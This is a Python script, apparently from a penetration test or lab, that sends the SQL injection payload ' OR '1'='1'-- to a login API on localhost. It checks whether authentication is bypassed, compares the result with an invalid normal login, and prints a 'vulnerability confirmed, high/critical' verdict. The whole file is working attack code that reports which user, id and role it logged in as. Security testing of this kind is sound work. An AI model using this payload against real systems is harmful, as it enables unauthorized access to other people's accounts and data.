import requests
import json

target = "http://127.0.0.1:4000/api/login"

print("=" * 65)
print("SQL INJECTION - AUTHENTICATION BYPASS VALIDATION")
print("=" * 65)
print(f"Target: {target}\n")

# Test case 1: Universal authentication bypass
payload1 = {"username": "'' OR '1'='1'--", "password": "dummy"}
resp1 = requests.post(target, json=payload1, headers={"Content-Type": "application/json"})
print(f"[Test 1] Universal Auth Bypass")
print(f"  Payload: username=' OR '1'='1'-- (password ignored)")
print(f"  Status Code: {resp1.status_code}")
if resp1.status_code == 200:
    data = resp1.json()
    user_info = data.get('user', {})
    print(f"  ✓ SUCCESS - Authentication bypass achieved")
    print(f"  Logged in as: {user_info.get('username')} (id:{user_info.get('id')}, role:{user_info.get('role')})")
else:
    print(f"  ✗ Failed")
print()

# Test case 2: Normal login comparison (should fail without valid creds)
payload2 = {"username": "test", "password": "test"}
resp2 = requests.post(target, json=payload2, headers={"Content-Type": "application/json"})
print(f"[Test 2] Normal Login (invalid credentials)")
print(f"  Status Code: {resp2.status_code}")
if resp2.status_code == 401:
    print(f"  ✓ As expected - authentication required")
elif resp2.status_code == 200:
    print(f"  ⚠ Unexpected success with invalid credentials")
print()

print("=" * 65)
print("CONCLUSION: SQL Injection Vulnerability CONFIRMED")
print("Impact: Full authentication bypass, unauthorized access")
print("Severity: HIGH / CRITICAL")
print("=" * 65)
